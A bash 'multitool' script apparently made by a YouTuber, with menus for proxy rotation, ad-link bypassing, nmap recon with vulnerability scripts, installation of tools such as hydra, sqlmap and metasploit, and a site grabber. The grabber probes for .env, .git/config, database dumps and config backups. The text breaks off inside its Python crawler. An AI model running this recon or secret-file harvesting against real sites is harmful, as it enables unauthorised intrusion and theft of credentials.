#!/usr/bin/env bash
# ================================================================
#  TR4GIX MULTITOOL v8.4
#  WORK ON TERMUX, LINUX AND WINDOWS
#  made by TR4GIX
#  follow @TR4GIX on youtube
# ================================================================
VERSION="8.4"
R='\033[1;31m'; G='\033[1;32m'; Y='\033[1;33m'; B='\033[1;34m'
C='\033[1;36m'; M='\033[1;35m'; W='\033[1;37m'; D='\033[0m'; DIM='\033[2m'

case "$(uname -s)" in
  Linux) if [ -n "$PREFIX" ] && [[ "$PREFIX" == *com.termux* ]]; then OS=termux; else OS=linux; fi;;
  Darwin) OS=mac;; MINGW*|MSYS*|CYGWIN*) OS=windows;; *) OS=linux;; esac
[ "$OS" = windows ] && PY=python || PY=python3

BASE="$HOME/tr4gix-mt"; LOOT="$BASE/loot"; WL="$BASE/wordlists"; PH="$BASE/phish"
LG="$BASE/logs"; DZR="$BASE/dossiers"; CFG="$BASE/config"; SCOPE="$BASE/scope.txt"
PROXY_LIST="$BASE/proxies.txt"; PROXY_DEAD="$BASE/.proxies_dead"; TARGETS="$BASE/targets.txt"
PLUGDIR="$BASE/plugins"; HOOK="$BASE/.grabber_hook"
mkdir -p "$LOOT" "$WL" "$PH" "$LG" "$DZR" "$PLUGDIR" 2>/dev/null
for f in .shodan_key .nvd_key "$SCOPE" "$PROXY_LIST" "$TARGETS" "$HOOK"; do [ -f "$f" ] || : > "$f"; done
[ -f "$CFG" ] || printf 'THREADS=12\nBUDGET=3000\nHITS=3\nDELAY=0\nPROXY=\nTHEME=neon\nSOC_YT=https://youtube.com/@TR4GIX\nSOC_DC=https://discord.gg/Kmtp9TuZnj\nSOC_TT=https://tiktok.com/@tr4gix\nUPDATE_URL=https://raw.githubusercontent.com/TR4GIX/TR4GIX-MULTITOOL/main\n' > "$CFG"
. "$CFG"
if [ "${UPDATE_URL:-}" = "https://raw.githubusercontent.com/tr4gix/tr4gix-mt/main" ]; then
  UPDATE_URL="https://raw.githubusercontent.com/TR4GIX/TR4GIX-MULTITOOL/main"
fi
YT="${SOC_YT:-https://youtube.com/@TR4GIX}"; DC="${SOC_DC:-https://discord.gg/Kmtp9TuZnj}"; TT="${SOC_TT:-https://tiktok.com/@tr4gix}"

theme(){ case "$THEME" in
  mono) R='\033[1m'; G=''; Y=''; B=''; C=''; M=''; W=''; DIM='\033[2m';;
  dark) R='\033[38;5;203m'; G='\033[38;5;114m'; Y='\033[38;5;179m'; B='\033[38;5;75m'
        C='\033[38;5;80m'; M='\033[38;5;176m'; W='\033[38;5;255m'; DIM='\033[2m';;
  *) :;; esac; }
theme

UAS=("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36"
     "Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 Chrome/120 Mobile Safari/537.36"
     "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0")
ua(){ printf '%s' "${UAS[$((RANDOM % ${#UAS[@]}))]}"; }
UA="$(ua)"

PROXY_IDX=0; PROXY_CUR=""
proxy_next(){
  if [ -s "$PROXY_LIST" ]; then
    local lines n
    if [ -s "$PROXY_DEAD" ]; then lines=$(grep -vxF -f "$PROXY_DEAD" "$PROXY_LIST" 2>/dev/null); else lines=$(cat "$PROXY_LIST"); fi
    n=$(printf '%s\n' "$lines" | grep -c .)
    if [ "$n" -gt 0 ]; then PROXY_IDX=$(( (PROXY_IDX + 1) % n ))
      PROXY_CUR=$(printf '%s\n' "$lines" | sed -n "$((PROXY_IDX+1))p")
      export HTTP_PROXY="$PROXY_CUR" HTTPS_PROXY="$PROXY_CUR" ALL_PROXY="$PROXY_CUR"; return; fi
  fi
  PROXY_CUR="$PROXY"
  [ -n "$PROXY_CUR" ] && export HTTP_PROXY="$PROXY_CUR" HTTPS_PROXY="$PROXY_CUR" || unset HTTP_PROXY HTTPS_PROXY ALL_PROXY
}
proxy_bad(){ [ -n "$PROXY_CUR" ] && { echo "$PROXY_CUR" >> "$PROXY_DEAD"; warn "proxy dead: $PROXY_CUR"; }; }
CURL(){ proxy_next; if [ -n "$PROXY_CUR" ]; then curl -x "$PROXY_CUR" --max-time 30 "$@"; else curl --max-time 30 "$@"; fi; }

CLEANUP=()
tmpfile(){ local f; f=$(mktemp 2>/dev/null || echo "$LG/tmp.$$.$RANDOM"); CLEANUP+=("$f"); echo "$f"; }
cleanup(){ local f; for f in "${CLEANUP[@]}"; do [ -e "$f" ] && rm -rf "$f" 2>/dev/null; done; }
trap 'echo; cleanup; phish_stop 2>/dev/null; warn "aborted"; exit 130' INT TERM

have(){ command -v "$1" >/dev/null 2>&1; }
need(){ have "$1" || { bad "missing: $1"; return 1; }; }
pause(){ echo; read -rp "  ${DIM}enter…${D}" _; }
ask(){ local v; read -rp "  ${C}▸${D} $1: " v; echo "$v"; }
is_root(){ [ "$(id -u)" = "0" ]; }
ok(){ echo -e "  ${G}✔${D} $*"; }; bad(){ echo -e "  ${R}✘${D} $*"; }
warn(){ echo -e "  ${Y}!${D} $*"; }; info(){ echo -e "  ${C}›${D} $*"; }
step(){ echo -e "\n${M}▌${D} ${W}$*${D}"; }; ex(){ echo -e "  ${DIM}ex → $*${D}"; }
panel(){ clear; echo -e "${M}╔══════════════════════════════════════════════════════════╗${D}"
  printf "${M}║${D} ${W}%-56s${D} ${M}║${D}\n" "$1"
  echo -e "${M}╚══════════════════════════════════════════════════════════╝${D}"; }
item(){ printf "  ${M}[${W}%s${M}]${D} %s\n" "$1" "$2"; }
back(){ echo; item 0 "back"; }
prompt(){ echo -ne "\n${R}┌──(${W}HACKER㉿TR4GIX${R})─[${C}~/tr4gix-mt${R}]\n${R}└─${W}\$${D} "; }
open_url(){ case $OS in termux) termux-open-url "$1";; linux) xdg-open "$1";;
  mac) open "$1";; windows) start "" "$1";; esac >/dev/null 2>&1; }
notify(){ have termux-notification && termux-notification --title TR4GIX --content "$1" >/dev/null 2>&1; }
pkg_add(){ case $OS in termux) pkg install -y "$@" >/dev/null 2>&1;;
  linux) { sudo apt install -y "$@" || apt install -y "$@"; } >/dev/null 2>&1;;
  mac) brew install "$@" >/dev/null 2>&1;; windows) warn "manual: $*";; esac; }
throttle(){ [ "${DELAY:-0}" -gt 0 ] 2>/dev/null && sleep "$(awk -v d="$DELAY" 'BEGIN{printf "%.3f",(d+rand()*d)/1000}')"; }

scope_check(){ [ -s "$SCOPE" ] || return 0
  local h=$1 l ok=0
  while read -r l; do [ -z "$l" ] && continue; case "$h" in *"$l"*) ok=1;; esac; done < "$SCOPE"
  [ $ok -eq 1 ] && { ok "in scope"; return 0; }
  warn "$h NOT in scope"; local a; a=$(ask "continue? y/N"); [ "$a" = y ]; }

DZ=""
dz_init(){ DZ="$DZR/$(printf '%s' "$1" | tr -c 'a-zA-Z0-9._-' '_')_$(date +%s)"; mkdir -p "$DZ"
  { echo "# $1"; echo "started $(date)"; } > "$DZ/target.md"; }
dz_log(){ [ -n "$DZ" ] && printf '\n## %s\n%s\n' "$(date '+%F %T')" "$1" >> "$DZ/notes.md"; }
dz_seal(){ [ -z "$DZ" ] || [ ! -d "$DZ" ] && { warn "no dossier"; return; }
  local p; read -rsp "  ${C}▸${D} password: " p; echo; local t; t=$(tmpfile)
  tar czf "$t" -C "$(dirname "$DZ")" "$(basename "$DZ")" 2>/dev/null
  printf '%s' "$p" | openssl enc -aes-256-cbc -pbkdf2 -iter 300000 -salt -in "$t" -out "$DZ.tar.gz.enc" -pass stdin
  [ -s "$DZ.tar.gz.enc" ] && { rm -rf "$DZ"; ok "$DZ.tar.gz.enc"; }; DZ=""; }

shot(){ local u=$1 o=$2
  if have chromium; then chromium --headless --disable-gpu --no-sandbox --hide-scrollbars --window-size=1280,900 --screenshot="$o" "$u" >/dev/null 2>&1
  elif have chromium-browser; then chromium-browser --headless --disable-gpu --no-sandbox --window-size=1280,900 --screenshot="$o" "$u" >/dev/null 2>&1
  elif have google-chrome; then google-chrome --headless --disable-gpu --no-sandbox --window-size=1280,900 --screenshot="$o" "$u" >/dev/null 2>&1
  elif have wkhtmltoimage; then wkhtmltoimage --width 1280 "$u" "$o" >/dev/null 2>&1
  else return 1; fi
  [ -s "$o" ]; }

owner_match(){ local s; s=$(printf '%s' "$1" | tr 'A-Z' 'a-z' | sed 's/^@//; s/ *$//')
  case "$s" in *tr4gix*|*0sami*) return 0;; esac; return 1; }
owner_screen(){ clear
echo -e "${M}  ████████╗██████╗ ██╗  ██╗ ██████╗ ██╗██╗  ██╗${D}"
echo -e "${M}  ╚══██╔══╝██╔══██╗██║  ██║██╔════╝ ██║╚██╗██╔╝${D}"
echo -e "${C}     ██║   ██████╔╝███████║██║  ███╗██║ ╚███╔╝ ${D}"
echo -e "${B}     ██║   ██║  ██║     ██║╚██████╔╝██║██╔╝ ██╗${D}"
echo -e "${R}  ╔════════════════════════════════════════════════╗"
echo -e "  ║  TARGET LOCKED — IT'S THE OWNER                ║"
echo -e "  ╚════════════════════════════════════════════════╝${D}"
info "alias ${W}TR4GIX${D} · @0sami_king1 · @0sami_kingyt"; pause; }

banner(){ clear
echo -e "${M} ████████╗██████╗ ██╗  ██╗ ██████╗ ██╗██╗  ██╗${D}"
echo -e "${M} ╚══██╔══╝██╔══██╗██║  ██║██╔════╝ ██║╚██╗██╔╝${D}"
echo -e "${C}    ██║   ██████╔╝███████║██║  ███╗██║ ╚███╔╝ ${D}"
echo -e "${C}    ██║   ██╔══██╗╚════██║██║   ██║██║ ██╔██╗ ${D}"
echo -e "${B}    ██║   ██║  ██║     ██║╚██████╔╝██║██╔╝ ██╗${D}"
echo -e "${B}    ╚═╝   ╚═╝  ╚═╝     ╚═╝ ╚═════╝ ╚═╝╚═╝  ╚═╝${D}"
echo -e "        ${Y}m u l t i t o o l${D} ${DIM}v$VERSION${D}"
echo -e "        ${M}made by TR4GIX${D}"
echo -e "        ${R}▶ follow @TR4GIX on youtube${D}"
echo -e "        ${C}WORK ON TERMUX, LINUX AND WINDOWS${D}"
echo -e "        ${DIM}os:$OS delay:${DELAY}ms proxies:$(grep -c . "$PROXY_LIST" 2>/dev/null || echo 0)${D}"; }

# ================= UPDATE =================
check_update(){
  [ -z "$UPDATE_URL" ] && { warn "no update url set"; pause; return; }
  info "checking $UPDATE_URL"
  local t remote
  t=$(tmpfile)
  CURL -fsSL "$UPDATE_URL/multitool.sh" -o "$t" || {
    bad "download failed — check repository/file"; pause; return;
  }
  remote=$(sed -n 's/^VERSION="\([^"]*\)".*/\1/p' "$t" | head -1)
  [ -n "$remote" ] || { bad "invalid update file (VERSION not found)"; pause; return; }
  if [ "$remote" = "$VERSION" ]; then
    ok "up to date (v$VERSION)"
    pause
    return
  fi
  warn "remote v$remote · local v$VERSION"
  local a
  a=$(ask "download update? y/N")
  [ "$a" = y ] || return
  cp "$0" "$0.bak" || { bad "could not create backup"; pause; return; }
  cp "$t" "$0" && chmod +x "$0" || {
    cp "$0.bak" "$0" 2>/dev/null
    bad "update failed — original restored"
    pause
    return
  }
  ok "updated — restart (backup: $0.bak)"
  pause
}

# ================= SOCIAL =================
social(){ panel socials
  item 1 "YouTube  @TR4GIX"; item 2 "Discord  group"; item 3 "TikTok   @tr4gix"; item 4 "copy all links"; back
  prompt; read -r c
  case $c in
    1) open_url "$YT"; ok "$YT";;
    2) open_url "$DC"; ok "$DC";;
    3) open_url "$TT"; ok "$TT";;
    4) printf '%s\n%s\n%s\n' "$YT" "$DC" "$TT" | tee "$LOOT/social.txt"; ok saved;;
    0) return;;
  esac; pause; }

# ================= SETUP =================
install_all(){ panel "install dependencies"
  pkg_add python3 python nmap whois dnsutils openssl curl wget git php jq unzip zip chromium
  $PY -m pip install --upgrade requests scapy beautifulsoup4 phonenumbers mmh3 pillow 2>/dev/null
  ok done; pause; }
install_tools(){ panel "install all tools"; warn "big download"; local a; a=$(ask "continue? y/N"); [ "$a" = y ] || return
  case $OS in
    termux) pkg_add nmap hydra sqlmap nikto gobuster ffuf dnsutils whois openssl python3 git \
             curl wget jq netcat-openbsd tcpdump zip unzip php binutils chromium;;
    linux) pkg_add nmap hydra sqlmap nikto dirb gobuster ffuf masscan dnsutils whois openssl \
            python3 git curl wget jq netcat-openbsd tcpdump aircrack-ng wireshark-cli \
            metasploit-framework exploitdb yt-dlp ffmpeg binutils chromium;;
    mac) pkg_add nmap hydra sqlmap nikto gobuster ffuf masscan whois openssl python3 git curl wget jq yt-dlp ffmpeg;;
    windows) warn "use winget";;
  esac
  $PY -m pip install --upgrade requests scapy phonenumbers dnspython mmh3 pillow 2>/dev/null; ok done; pause; }
check_deps(){ panel "dependency check"
  for t in python3 curl openssl jq nmap git zip dig chromium; do have "$t" && ok "$t" || bad "$t"; done; pause; }

settings(){ panel settings
  info "threads=$THREADS budget=$BUDGET hits=$HITS delay=${DELAY}ms theme=$THEME"
  local v; v=$(ask "threads [$THREADS]"); [ -n "$v" ] && THREADS=$v
  v=$(ask "budget [$BUDGET]"); [ -n "$v" ] && BUDGET=$v
  v=$(ask "hit cap [$HITS]"); [ -n "$v" ] && HITS=$v
  v=$(ask "delay ms [$DELAY]"); [ -n "$v" ] && DELAY=$v
  v=$(ask "theme neon/dark/mono [$THEME]"); [ -n "$v" ] && THEME=$v
  v=$(ask "single proxy [$PROXY]"); PROXY=$v
  step socials
  v=$(ask "youtube [$SOC_YT]"); [ -n "$v" ] && SOC_YT=$v
  v=$(ask "discord [$SOC_DC]"); [ -n "$v" ] && SOC_DC=$v
  v=$(ask "tiktok [$SOC_TT]"); [ -n "$v" ] && SOC_TT=$v
  v=$(ask "update url [$UPDATE_URL]"); [ -n "$v" ] && UPDATE_URL=$v
  printf 'THREADS=%s\nBUDGET=%s\nHITS=%s\nDELAY=%s\nPROXY=%s\nTHEME=%s\nSOC_YT=%s\nSOC_DC=%s\nSOC_TT=%s\nUPDATE_URL=%s\n' \
    "$THREADS" "$BUDGET" "$HITS" "$DELAY" "$PROXY" "$THEME" "$SOC_YT" "$SOC_DC" "$SOC_TT" "$UPDATE_URL" > "$CFG"
  YT="$SOC_YT"; DC="$SOC_DC"; TT="$SOC_TT"; theme; ok saved; pause; }

proxy_mgr(){ panel "proxy rotation"; info "$(grep -c . "$PROXY_LIST") proxies"
  item 1 "add"; item 2 "import file"; item 3 "fetch free list"; item 4 "clear dead"; item 5 "test all"; back
  prompt; read -r c
  case $c in
    1) local v; v=$(ask proxy); [ -n "$v" ] && echo "$v" >> "$PROXY_LIST";;
    2) local f; f=$(ask file); [ -f "$f" ] && cat "$f" >> "$PROXY_LIST";;
    3) CURL -s "https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=5000" | grep -E '^[0-9.]+:[0-9]+$' | sed 's#^#http://#' >> "$PROXY_LIST"; sort -u "$PROXY_LIST" -o "$PROXY_LIST";;
    4) : > "$PROXY_DEAD";;
    5) local p; while read -r p; do CURL -s -x "$p" -o /dev/null "https://api.ipify.org" && ok "$p" || echo "$p" >> "$PROXY_DEAD"; done < "$PROXY_LIST";;
  esac; pause; }

scope_edit(){ panel scope; cat "$SCOPE" 2>/dev/null | sed 's/^/  /'
  local v; v=$(ask "add host (blank=done)"); while [ -n "$v" ]; do echo "$v" >> "$SCOPE"; v=$(ask "add host"); done; pause; }

# ================= PLUGIN STORE =================
PLUG_LIST=()
load_plugins(){ local p; for p in "$PLUGDIR"/*.sh; do [ -f "$p" ] && . "$p"; done; }

store_available(){ cat <<'IDX'
whois_bulk|whois a whole list of domains
headers|dump raw response headers for a url
cert_info|print the TLS certificate of a host
dnsall|every DNS record type for a domain
portwatch|watch a port and alert when it changes
hashdir|sha256 every file in a directory
screenshot|headless screenshot of a url
httpstatus|bulk HTTP status check from a list
IDX
}

store_fetch(){
  case "$1" in
    whois_bulk) cat <<'P'
plugin_whois_bulk(){
  panel "plugin: whois bulk"; local f; f=$(ask "domain list"); [ -f "$f" ] || { pause; return; }
  while read -r d; do [ -z "$d" ] && continue; echo -e "\n${M}── $d ──${D}"; whois "$d" 2>/dev/null | grep -iE 'registrar|creation|expiry|name server'; throttle; done < "$f"
  pause
}
PLUG_LIST+=("whois_bulk|whois a whole list of domains")
P
    ;;
    headers) cat <<'P'
plugin_headers(){
  panel "plugin: headers"; local u; u=$(ask url); [ -z "$u" ] && return
  CURL -sI -A "$(ua)" "$u" | sed 's/^/  /'; pause
}
PLUG_LIST+=("headers|dump raw response headers for a url")
P
    ;;
    cert_info) cat <<'P'
plugin_cert_info(){
  panel "plugin: cert"; local h; h=$(ask "host:443"); h=${h:-example.com:443}
  echo | openssl s_client -connect "$h" -servername "${h%%:*}" 2>/dev/null | openssl x509 -noout -subject -issuer -dates -ext subjectAltName; pause
}
PLUG_LIST+=("cert_info|print the TLS certificate of a host")
P
    ;;
    dnsall) cat <<'P'
plugin_dnsall(){
  panel "plugin: dnsall"; local d; d=$(ask domain)
  for t in A AAAA MX NS TXT SOA CAA SRV; do echo -e "\n${M}── $t ──${D}"; dig +short "$t" "$d"; done; pause
}
PLUG_LIST+=("dnsall|every DNS record type for a domain")
P
    ;;
    portwatch) cat <<'P'
plugin_portwatch(){
  panel "plugin: portwatch"; local h p; h=$(ask host); p=$(ask "port [80]"); p=${p:-80}
  local last=""; info "ctrl-c to stop"
  while :; do
    if $PY -c "import socket,sys;s=socket.socket();s.settimeout(3);sys.exit(0 if s.connect_ex(('$h',$p))==0 else 1)"; then cur=open; else cur=closed; fi
    if [ "$cur" != "$last" ]; then
      [ "$last" = open ] && bad closed || ok open
      notify "port $p $cur"; last=$cur
    fi
    sleep 10
  done
}
PLUG_LIST+=("portwatch|watch a port and alert when it changes")
P
    ;;
    hashdir) cat <<'P'
plugin_hashdir(){
  panel "plugin: hashdir"; local d; d=$(ask "directory"); [ -d "$d" ] || { pause; return; }
  local o="$LOOT/hashes_$(date +%s).txt"; find "$d" -type f -exec sha256sum {} \; | tee "$o"; ok "$o"; pause
}
PLUG_LIST+=("hashdir|sha256 every file in a directory")
P
    ;;
    screenshot) cat <<'P'
plugin_screenshot(){
  panel "plugin: screenshot"; local u; u=$(ask url); local o="$LOOT/shot_$(date +%s).png"
  if shot "$u" "$o"; then ok "$o"; open_url "$o"; else warn "no headless browser"; fi; pause
}
PLUG_LIST+=("screenshot|headless screenshot of a url")
P
    ;;
    httpstatus) cat <<'P'
plugin_httpstatus(){
  panel "plugin: httpstatus"; local f; f=$(ask "url list"); [ -f "$f" ] || { pause; return; }
  while read -r u; do [ -z "$u" ] && continue
    c=$(CURL -s -o /dev/null -w '%{http_code}' -L "$u"); echo "  $c  $u"; throttle
  done < "$f"; pause
}
PLUG_LIST+=("httpstatus|bulk HTTP status check from a list")
P
    ;;
  esac
}

store_menu(){ while :; do panel "plugin store"; local i=1 n d
  for n in $(store_available | cut -d'|' -f1); do
    d=$(store_available | grep "^$n|" | cut -d'|' -f2)
    if [ -f "$PLUGDIR/$n.sh" ]; then printf "  ${M}[${W}%s${M}]${D} %-14s ${G}installed${D}\n" "$i" "$n"
    else printf "  ${M}[${W}%s${M}]${D} %-14s %s\n" "$i" "$n" "$d"; fi
    i=$((i+1))
  done
  back; prompt; read -r c
  [ "$c" = 0 ] && break
  n=$(store_available | sed -n "${c}p" | cut -d'|' -f1); [ -z "$n" ] && continue
  if [ -f "$PLUGDIR/$n.sh" ]; then ok "already installed"; else
    store_fetch "$n" > "$PLUGDIR/$n.sh" && ok "installed $n — restart to load"; fi
  pause; done; }

plugin_new(){ panel "new plugin"; local n; n=$(ask "name"); [ -z "$n" ] && return
  printf 'plugin_%s(){\n  panel "plugin: %s"\n  # your code\n  pause\n}\nPLUG_LIST+=("%s|my plugin")\n' "$n" "$n" "$n" > "$PLUGDIR/$n.sh"
  ok "$PLUGDIR/$n.sh"; pause; }

menu_plugins(){ while :; do panel plugins; local i=1 p
  [ ${#PLUG_LIST[@]} -eq 0 ] && info "none loaded"
  for p in "${PLUG_LIST[@]}"; do item "$i" "${p%%|*} — ${p#*|}"; i=$((i+1)); done
  item s "plugin store"; item n "new plugin"; item r "reload"; back
  prompt; read -r c
  [ "$c" = s ] && { store_menu; PLUG_LIST=(); load_plugins; continue; }
  [ "$c" = n ] && { plugin_new; PLUG_LIST=(); load_plugins; continue; }
  [ "$c" = r ] && { PLUG_LIST=(); load_plugins; ok reloaded; pause; continue; }
  [ "$c" = 0 ] && break
  p="${PLUG_LIST[$((c-1))]%%|*}"; [ -n "$p" ] && "plugin_$p"; done; }

# ================= BYPASSER =================
SHORT_HOSTS="linkvertise.com link-to.net rekonise.com sub2get.com sub2unlock.net boost.ink mboost.me ouo.io exe.io sh.st adf.ly bc.vc cuty.io droplink.co gplinks.co tnlink.in"
byp_core(){ local u=$1 body r d b
  body=$(CURL -sL -A "$(ua)" "$u" 2>/dev/null)
  case "$u" in
    *linkvertise*|*link-to.net*) local i; i=$(printf '%s' "$u" | grep -oP 'link(?:vertise|-to)\.(?:com|net)/\K[0-9]+' | head -1)
      [ -n "$i" ] && CURL -s "https://publisher.linkvertise.com/api/v1/redirect/link/static/$i" -H "Accept: application/json" | grep -oP '"target"\s*:\s*"\K[^"]+';;
    *rekonise*) local s; s=$(printf '%s' "$u" | grep -oP 'rekonise\.com/\K[^/?]+' | head -1)
      [ -n "$s" ] && CURL -s "https://api.rekonise.com/links/$s" | grep -oP '"url"\s*:\s*"\K[^"]+';;
    *sub2get*) local s; s=$(printf '%s' "$u" | grep -oP 'sub_id=\K[0-9]+' | head -1)
      [ -n "$s" ] && CURL -s "https://api.sub2get.com/subs/get?sub_id=$s" | grep -oP '"url"\s*:\s*"\K[^"]+';;
  esac
  r=$(printf '%s' "$u" | grep -oP '[?&]r=\K[A-Za-z0-9+/=_-]+' | head -1)
  [ -n "$r" ] && { d=$(printf '%s' "$r" | tr '_-' '/+' | base64 -d 2>/dev/null); case "$d" in http*) echo "$d"; return;; esac; }
  printf '%s' "$body" | grep -oiP '(?:http-equiv="refresh" content="[^"]*url=|window\.location(?:\.href)?\s*=\s*|location\.replace\()["'"'"']?\Khttps?://[^"'"'"' >]+' | head -3
  for b in $(printf '%s' "$body" | grep -oP '["'"'"']\K[A-Za-z0-9+/=]{28,}' | head -8); do
    d=$(printf '%s' "$b" | base64 -d 2>/dev/null); case "$d" in http*) echo "$d";; esac; done | head -3; }
link_bypass(){ panel "link bypasser"; local u; u=$(ask link); [ -z "$u" ] && return; case "$u" in http*) ;; *) u="https://$u";; esac
  local cur=$u h=0 res
  while [ $h -lt 5 ]; do h=$((h+1)); step "hop $h"; info "$cur"; throttle
    res=$(byp_core "$cur" | head -1); [ -z "$res" ] && { warn "no target"; break; }; ok "→ $res"
    local host; host=$(printf '%s' "$res" | grep -oP '(?<=//)[^/]+'); local sh=0 s
    for s in $SHORT_HOSTS; do case "$host" in *"$s"*) sh=1;; esac; done
    [ $sh -eq 0 ] && { echo; ok "${G}FINAL: $res${D}"; echo "$res" >> "$LOOT/bypassed.txt"; break; }
    cur=$res; done; pause; }

# ================= DOWNLOADS =================
dl_menu(){ panel downloads
  item 1 "PuTTY"; item 2 "FiveM"; item 3 "Windows 11 ISO"; item 4 "MAS activation"; item 5 "Termux:API"; back
  prompt; read -r c
  case $c in
    1) open_url "https://www.chiark.greenend.org.uk/~sgtatham/putty/latest.html";;
    2) open_url "https://fivem.net/";;
    3) open_url "https://www.microsoft.com/software-download/windows11";;
    4) open_url "https://massgrave.dev/";;
    5) open_url "https://f-droid.org/packages/com.termux.api/";;
    0) return;;
  esac; pause; }

# ================= RECON =================
n_auto_run(){ local t=$1; need nmap || return; scope_check "$t" || return
  dz_init "$t"; local rep="$DZ/recon.txt" F="-sT"; is_root && F="-sS"
  { echo "RECON $t"; date; } > "$rep"
  step "1/5 top-1000"; nmap $F -T4 --top-ports 1000 --open "$t" -oG "$rep.g" 2>/dev/null | grep -E '^[0-9]+/tcp' | tee -a "$rep"
  step "2/5 full"; nmap $F -T4 -p- --open "$t" -oG "$rep.g2" 2>/dev/null | grep -E '^[0-9]+/tcp' | tee -a "$rep"
  local p; p=$( { grep -ohP '^\d+(?=/tcp)' "$rep"; grep -oP '\d+(?=/open)' "$rep.g" "$rep.g2" 2>/dev/null; } | sort -un | paste -sd, - )
  rm -f "$rep.g" "$rep.g2"; [ -z "$p" ] && { bad "nothing open"; return; }
  ok "open: $p" | tee -a "$rep"
  step "3/5 services"; nmap $F -T4 -sV -sC -p "$p" "$t" -oX "$DZ/services.xml" 2>/dev/null | tee -a "$rep" | grep -E '^[0-9]+/tcp'
  step "4/5 vuln"; nmap $F -T4 --script vuln -p "$p" "$t" 2>/dev/null | grep -iE 'VULNERABLE|CVE-' | head -30 | tee -a "$rep"
  step "5/5 udp"; nmap -sU -T4 --top-ports 100 --open "$t" 2>/dev/null | grep -E '^[0-9]+/udp' | tee -a "$rep"
  ok "dossier $DZ"; dz_log "ports $p"; }
n_auto(){ panel "auto recon"; local t; t=$(ask target); [ -z "$t" ] && return; n_auto_run "$t"; notify "recon done"; pause; }

batch_mode(){ panel "batch recon"; local done_f="$TARGETS.done"
  [ -f "$TARGETS" ] || { : > "$TARGETS"; warn "created $TARGETS"; pause; return; }
  item r "reset"; item s "start / resume"; back; local m; read -rp "  ${C}▸${D} " m
  [ "$m" = r ] && { : > "$done_f"; ok reset; pause; return; }
  [ "$m" = s ] || return
  local all todo; all=$(grep -c . "$TARGETS"); todo=$(grep -vxF -f "$done_f" "$TARGETS" 2>/dev/null | grep -c . || echo 0)
  info "$all total · $todo left"; local i=0 t
  while read -r t; do [ -z "$t" ] && continue; grep -qxF "$t" "$done_f" && continue
    i=$((i+1)); echo; echo -e "${M}══ $i/$todo  $t ══${D}"; n_auto_run "$t"; echo "$t" >> "$done_f"
  done < "$TARGETS"
  ok complete; notify "batch done"; pause; }

# ================= GRAB =================
GRAB_EXT="html htm php asp aspx jsp js mjs json xml yml yaml toml ini conf env sql sqlite db bak backup old log txt md csv pdf zip tar gz 7z rar css map svg png jpg jpeg gif webp ico mp3 mp4"
grab_common(){ printf '%s\n' robots.txt sitemap.xml .env .env.local .git/config .htaccess web.config \
  package.json composer.json manifest.json sw.js service-worker.js .well-known/security.txt \
  backup.zip backup.sql db.sql dump.sql db.sqlite data.json config.json config.php wp-config.php.bak; }

grab_site(){ panel "site grabber → zip"; local s; s=$(ask site); [ -z "$s" ] && return
  s=$(printf '%s' "$s" | sed -E 's#^https?://##; s#/.*$##'); owner_match "$s" && owner_screen
  scope_check "$s" || return; dz_init "$s"
  echo -e "\n  ${M}[${W}1${M}]${D} full   ${M}[${W}2${M}]${D} code+docs   ${M}[${W}3${M}]${D} custom"
  local mode ex; read -rp "  ${C}▸${D} mode: " mode
  case $mode in 1)mode=all;ex="";; 2)mode=code;ex="$GRAB_EXT";; 3)mode=code;ex=$(ask "ext");ex=${ex:-$GRAB_EXT};; *) return;; esac
  local maxd; maxd=$(ask "depth [3]"); maxd=${maxd:-3}
  local maxp; maxp=$(ask "pages [400]"); maxp=${maxp:-400}
  local base="https://$s"; CURL -s -o /dev/null -m 8 "$base" || base="http://$s"
  local out="$DZ/site" state="$DZ/crawl.state" common="$DZ/common.txt"; mkdir -p "$out"; grab_common > "$common"
  local resume=no; [ -f "$state" ] && { resume=yes; ok resuming; }
  step "crawl $base"
  $PY - "$base" "$out" "$maxp" "$maxd" "$mode" "$ex" "$DZ/manifest.txt" "$common" "$state" "$resume" <<'PY'
import sys, os, re, json, hashlib, time, threading, zipfile, requests
from urllib.parse import urljoin, urlparse
from concurrent.futures import ThreadPoolExecutor
from collections import deque, Counter
requests.packages.urllib3.disable_warnings()
start,outdir,maxp,maxd,mode,exts,man,common,state,resume = sys.argv[1:11]
maxp,maxd = int(maxp),int(maxd); EX=set(exts.lower().split()); host=urlparse(start).netloc
MAX=8*1024*1024; lk=threading.Lock(); seen=set(); q=deque(); sv=Counter(); pg=[0]; ac=[0]; ln=[]; last=[0]
if resume=="yes" and os.path.exists(state):
    try:
        d=json.load(open(state)); seen=set(d.get("seen",[])); q=deque((u,0) for u in d.get("q",[])); sv=Counter(d.get("sv",{})); ln=d.get("ln",[])
    except Exception: pass
def cl(r): return re.sub(r"[^A-Za-z0-9._/-]","_",r)
def save(u,p,e,b):
    rel=cl((p or "/index").strip("/") or "index"); qs=urlparse(u).query
    if qs: rel+="__"+hashlib.md5(qs.encode()).hexdigest()[:8]
    if not os.path.splitext(rel)[1] and e: rel+="."+e
    d=os.path.join(outdir,rel.replace("/","_"))
    if os.path.exists(d): return
    try: open(d,"wb").write(b)
    except Exception: return
    with lk: sv[e or "noext"]+=1; ln.append(f"{u} → {d}")
def ext(t):
    o=[]
    for m in re.finditer(r'(?:href|src|action|poster|data-src)=["\']([^"\'#\s>]+)',t,re.I): o.append(m.group(1))
    for m in re.finditer(r'srcset=["\']([^"\']+)',t,re.I):
        for p in m.group(1).split(","): o.append(p.strip().split(" ")[0])
    for m in re.finditer(r'url\(\s*["\']?([^"\')\s]+)',t): o.append(m.group(1))
    for m in re.finditer(r'<loc>\s*([^<\s]+)',t,re.I): o.append(m.group(1))
    for m in re.finditer(r'sourceMappingURL=([^\s*]+)',t): o.append(m.group(1))
    for m in re.finditer(r'(?:fetch|import|require)\s*\(\s*["\']([^"\']{2,140})["\']',t): o.append(m.group(1))
    return o
def fetch(u,dep):
    try:
        with lk:
            if u in seen: return
            seen.add(u)
        r=requests.get(u,headers={"User-Agent":"Mozilla/5.0 Chrome/120"},timeout=12,verify=False,stream=True)
        ct=r.headers.get("content-type","").lower(); b=r.raw.read(MAX+1); c=r.status_code; r.close()
        if c!=200: return
        p=urlparse(u).path; e=os.path.splitext(p)[1].lstrip(".").lower()
        with lk: pg[0]+=1; print(f"\r  {pg[0]}/{maxp} · {sum(sv.values())} saved",end="",flush=True)
